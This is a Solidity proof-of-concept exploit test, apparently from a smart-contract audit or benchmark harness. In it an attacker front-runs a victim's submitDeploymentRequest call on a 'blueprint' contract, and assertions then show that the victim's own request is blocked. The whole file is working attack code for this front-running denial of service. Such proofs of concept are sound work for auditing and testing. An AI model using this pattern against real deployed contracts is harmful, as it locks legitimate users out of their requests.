// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_397_L08_r1 is ExhibitHarness {
    function _createRequest(address user, bytes32 pid, string memory proposal)
        internal
        returns (bytes32 requestID)
    {
        vm.prank(user);
        requestID = blueprint.createProjectIDAndDeploymentRequest(pid, proposal, "server");
    }

    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        bytes32 projectA = bytes32(uint256(0xA1));
        bytes32 projectB = bytes32(uint256(0xB2));

        bytes32 requestA = _createRequest(victim, projectA, "proposalA");
        bytes32 requestB = _createRequest(victim, projectB, "proposalB");

        bytes memory dataB = abi.encodeWithSelector(
            blueprint.submitDeploymentRequest.selector, projectB, requestB
        );
        vm.prank(victim);
        bool okBefore = _probe("submitDeploymentRequest", address(blueprint), dataB);
        assertTrue(okBefore, "legitimate pickup before attack failed");

        // Attacker front-runs and claims requestA.
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(projectA, requestA);

        bytes memory dataA = abi.encodeWithSelector(
            blueprint.submitDeploymentRequest.selector, projectA, requestA
        );
        vm.prank(victim);
        bool okAfter = _probe("submitDeploymentRequest", address(blueprint), dataA);
        assertFalse(okAfter, "victim pickup should be blocked after attacker claim");

        // Boundary/double-claim observation: second attacker claim should revert.
        vm.prank(attacker);
        (bool doubleClaimOk, ) = address(blueprint).call(
            abi.encodeWithSelector(
                blueprint.submitDeploymentRequest.selector, projectA, requestA
            )
        );
        doubleClaimOk; // no assertion: main DoS impact is already asserted above
    }
}
